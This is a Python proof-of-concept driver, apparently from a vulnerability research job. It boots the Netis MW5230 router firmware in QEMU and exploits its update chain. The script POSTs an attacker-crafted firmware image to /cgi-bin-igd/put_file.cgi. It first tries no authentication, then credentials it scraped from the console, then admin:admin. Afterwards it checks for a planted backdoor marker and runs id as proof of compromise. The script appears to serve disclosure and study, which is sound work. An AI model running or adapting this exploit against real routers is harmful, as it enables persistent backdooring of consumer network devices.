#!/usr/bin/env python3
"""B13-29 PoC driver: full-system QEMU (qemu-system-mips -M malta, Debian 4.19 Malta kernel).

The Netis MW5230 V2.2.39550 userland is booted exactly the way the vendor /sbin/init
starts it (vendor /etc/profile -> boa, dnrd, udhcpd, miniigd ...).  The NOR flash is
emulated by a 16 MiB RAM-backed MTD device (mtdram) that holds the running vendor image.

  run_vm.py vendor   vendor rootfs; runs the update-chain PoC against the vendor binaries:
                     console -> /tmp/checkupfile (control + crafted image),
                     HTTP    -> POST crafted image to /cgi-bin-igd/put_file.cgi (boa -> cgitest.cgi
                               -> checkupfile -> update_main -> emulated flash)
  run_vm.py evil     rootfs extracted from the attacker-crafted image (backdoor at boot),
                     plus the negative-control checksum test.

usage: run_vm.py <vendor|evil>
scratch/logs: <report_dir>/_work/vm_<mode>/
"""
import base64, http.client, json, os, re, shlex, signal, socket, subprocess as sp, sys, threading, time

signal.signal(signal.SIGTERM, lambda *a: sys.exit(143))  # run the finally block: terminate *our* VM
signal.signal(signal.SIGHUP, lambda *a: sys.exit(129))
from pathlib import Path

HERE = Path(__file__).resolve().parent
RD = HERE.parents[1]
WORK = RD / '_work'
MODE = sys.argv[1] if len(sys.argv) > 1 else 'vendor'
LOG = WORK / ('vm_' + MODE)
LOG.mkdir(parents=True, exist_ok=True)
ROOTFS = WORK / ('rootfs' if MODE == 'vendor' else 'extracted')
KERNEL = Path.home() / 'datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta'
CPIO = WORK / (MODE + '.cpio.gz')
VENDOR_LEN, EVIL_LEN = 10349732, 10350416

env = dict(os.environ, B13_WORK=str(WORK))
sp.check_call([sys.executable, '-I', str(HERE / 'pack.py'), str(ROOTFS), MODE, str(CPIO)], env=env)

with socket.socket() as s:
    s.bind(('127.0.0.1', 0))
    port = s.getsockname()[1]
others = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
(LOG / 'qemu.other-before.txt').write_text(others)
cmd = ['qemu-system-mips', '-M', 'malta', '-cpu', '24Kf', '-m', '256', '-nodefaults', '-display', 'none',
       '-no-reboot', '-no-shutdown', '-monitor', 'unix:%s,server=on,wait=off' % (LOG / 'mon.sock'),
       '-serial', 'stdio', '-kernel', str(KERNEL), '-initrd', str(CPIO),
       '-append', 'console=ttyS0,115200 rdinit=/init panic=2 ' + MODE,
       '-netdev', 'user,id=lan,restrict=on,ipv6=off,net=192.168.1.0/24,host=192.168.1.2,'
                  'hostfwd=tcp:127.0.0.1:%d-192.168.1.1:80' % port,
       '-device', 'pcnet,netdev=lan']
(LOG / 'qemu.cmd').write_text(shlex.join(cmd) + '\n')

buf = bytearray()
lock = threading.Lock()
console = open(LOG / 'console.log', 'wb')
summary = dict(mode=MODE, host_port=port, started=time.strftime('%Y-%m-%dT%H:%M:%S%z'), steps=[])

def reader():
    while True:
        chunk = vm.stdout.read1(4096)
        if not chunk:
            break
        with lock:
            buf.extend(chunk)
        console.write(chunk)
        console.flush()

def wait_for(pat, timeout, start=None):
    """Wait until bytes `pat` appear on the serial console; return index or -1."""
    t0 = time.monotonic()
    pos = 0 if start is None else start
    while time.monotonic() - t0 < timeout:
        if vm.poll() is not None and not False:
            pass
        with lock:
            i = buf.find(pat, pos)
            if i >= 0:
                return i
            pos = max(pos, len(buf) - len(pat))
        if vm.poll() is not None:
            break
        time.sleep(0.2)
    return -1

def send(line):
    vm.stdin.write(line.encode() + b'\n')
    vm.stdin.flush()

def mon(c, timeout=10):
    s = socket.socket(socket.AF_UNIX)
    s.settimeout(timeout)
    s.connect(str(LOG / 'mon.sock'))
    def rd():
        data = b''
        while b'(qemu)' not in data:
            c2 = s.recv(65536)
            if not c2:
                break
            data += c2
        return data.decode('latin1')
    rd()
    s.sendall(c.encode() + b'\n')
    r = rd()
    s.close()
    return r

def hq(method, path, body=None, headers=None, timeout=8):
    c = http.client.HTTPConnection('127.0.0.1', port, timeout=timeout)
    try:
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse()
        data = r.read()
        return dict(status=r.status, reason=r.reason, headers=dict(r.getheaders()), body=data)
    except Exception as e:  # noqa
        return dict(error='%s: %s' % (type(e).__name__, e))
    finally:
        c.close()

def step(name, **kw):
    kw.update(t=time.strftime('%H:%M:%S'), step=name)
    summary['steps'].append(kw)
    print(json.dumps(kw, default=str), flush=True)

step('qemu-start', port=port)
vm = sp.Popen(cmd, stdin=sp.PIPE, stdout=sp.PIPE, stderr=open(LOG / 'qemu.stderr.log', 'wb'), cwd=WORK)
step('qemu-spawned', pid=vm.pid)
threading.Thread(target=reader, daemon=True).start()
try:
    # vendor BusyBox init starts the console shell (/etc/profile) right away; answer the
    # 'Please press Enter' prompt if this build prints it
    t0 = time.monotonic()
    sent = False
    while time.monotonic() - t0 < 150:
        with lock:
            hit = b'Please press Enter' in buf
            done = b'END init.sh' in buf
        if hit and not sent:
            send('')
            sent = True
        if done:
            break
        time.sleep(0.3)
    if not done:
        step('vendor-boot', note='END init.sh not seen')
    else:
        i = wait_for(b'END init.sh', 150)
        step('vendor-boot', end_init_sh=i >= 0)
        t0 = time.monotonic()
        r = None
        while time.monotonic() - t0 < 60:
            r = hq('GET', '/', headers={'Host': '192.168.1.1'})
            if r.get('status') == 200:
                break
            time.sleep(1)
        (LOG / 'http_index.txt').write_text(json.dumps(r, default=lambda b: b[:400].decode('latin1', 'replace'), indent=1))
        step('http-get-root', status=r.get('status'), error=r.get('error'), server=r.get('headers', {}).get('Server'))
        if MODE == 'vendor':
            pos = len(buf)
            send('sh /lab/poc1.sh')
            i = wait_for(b'=== B13POC1 done ===', 150, pos)
            step('poc1', done=i >= 0)
            time.sleep(1)
            with lock:
                text = bytes(buf).decode('latin1')
            (LOG / 'console.filtered.txt').write_text('\n'.join(
                l.rstrip('\r') for l in text.split('\n') if re.search(r'B13POC|\[(env|bin|flash|web|control|PoC|staged|upstatus)\]|checkupfile|swversion|UUID|fmCheck|CheckSUM|update_main|erase|wrote|igdmptd|rsa|file_err|file_update|reboot|Check ', l)))
            m = re.search(r'B13PASSWD (.*?)[\r\n]', text)
            creds = []
            if m:
                for tok in m.group(1).split():
                    if ':' in tok:
                        creds.append(tok.strip())
            evil = (WORK / 'evil.bin').read_bytes()
            boundary = '----B13PoCBoundary'
            body = ('--%s\r\nContent-Disposition: form-data; name="put_file"; filename="evil.bin"\r\n'
                    'Content-Type: application/octet-stream\r\n\r\n' % boundary).encode() + evil + \
                   ('\r\n--%s--\r\n' % boundary).encode()
            hdr = {'Host': '192.168.1.1', 'Connection': 'close',
                   'Content-Type': 'multipart/form-data; boundary=' + boundary}
            pos = len(buf)
            attempts = []
            variants = [('none', None)] + [(c, c) for c in creds] + [('admin:admin', 'admin:admin')]
            for label, cred in variants:
                if label != 'none' and attempts and attempts[-1].get('status') not in (401, 403):
                    break
                h = dict(hdr)
                if cred:
                    h['Authorization'] = 'Basic ' + base64.b64encode(cred.encode()).decode()
                r = hq('POST', '/cgi-bin-igd/put_file.cgi', body, h, timeout=30)
                (LOG / ('http_upload_%s.txt' % label.replace(':', '_'))).write_text(json.dumps(
                    r, default=lambda b: b[:3000].decode('latin1', 'replace'), indent=1))
                attempts.append(dict(auth=label, status=r.get('status'), error=r.get('error'),
                                     body_bytes=len(r.get('body', b''))))
                step('http-upload', auth=label, status=r.get('status'), error=r.get('error'))
                if r.get('status') not in (401, 403):
                    break
            summary['upload_attempts'] = attempts
            # is the guest still alive?
            time.sleep(5)
            st = mon('info status')
            mst = re.search(r'VM status: .*', st)
            step('vm-state', status=mst.group(0) if mst else st[-120:])
            if 'running' in st:
                pos = len(buf)
                send('sh /lab/poc2.sh')
                i = wait_for(b'=== B13POC2 done ===', 90, pos)
                step('poc2', done=i >= 0)
            # if the guest asked for a reboot, QEMU (-no-reboot -no-shutdown) keeps the VM paused instead of
            # resetting it.  The mtdram pages are vmalloc'ed (physically scattered), so the flash content
            # cannot be extracted from a RAM dump; the write itself is evidenced by the update_main lines.
            time.sleep(3)
            st = mon('info status')
            mst = re.search(r'VM status: .*', st)
            step('final-vm-state', status=mst.group(0).strip() if mst else st[-120:])
                # ram.bin is kept in _work/ for re-analysis; _work/ is deleted at the end of the job
        else:
            pos = 0
            i = wait_for(b'B13-29-PWNED', 60, pos)
            step('evil-backdoor-marker', seen=i >= 0)
            t0 = time.monotonic()
            r = None
            while time.monotonic() - t0 < 60:
                r = hq('GET', '/', headers={'Host': '192.168.1.1'})
                if r.get('status') == 200:
                    break
                time.sleep(1)
            step('http-get-root', status=r.get('status'), error=r.get('error'))
            time.sleep(2)
            pos = len(buf)
            send('cat /tmp/pwned; /lab/busybox id; echo B13PWNED-FILE-END')
            i = wait_for(b'B13PWNED-FILE-END', 30, pos)
            wait_for(b'B13PWNED-FILE-END', 20, pos + 10)
            pos = len(buf)
            send('sh /lab/poc3.sh')
            i = wait_for(b'=== B13POC3 done ===', 120, pos)
            step('poc3', done=i >= 0)
            time.sleep(1)
            with lock:
                text = bytes(buf).decode('latin1')
            (LOG / 'console.filtered.txt').write_text('\n'.join(
                l.rstrip('\r') for l in text.split('\n') if re.search(r'B13POC|B13-29-PWNED|PWNED|uid=|\[(env|bin|flash|control|PoC|neg)\]|checkupfile|swversion|UUID|fmCheck|CheckSUM|file_err|B13 guest', l)))
finally:
    with lock:
        text = bytes(buf).decode('latin1')
    (LOG / 'console.txt').write_text(text.replace('\r\n', '\n').replace('\r', ''))
    if vm.poll() is None:
        vm.terminate()
        try:
            vm.wait(timeout=10)
        except sp.TimeoutExpired:
            vm.kill()
            vm.wait()
    summary['finished'] = time.strftime('%Y-%m-%dT%H:%M:%S%z')
    summary['qemu_exit'] = vm.returncode
    (LOG / 'result.json').write_text(json.dumps(summary, indent=1, default=str) + '\n')
    (LOG / 'qemu.other-after.txt').write_text(sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout)
    print('qemu exit', vm.returncode)
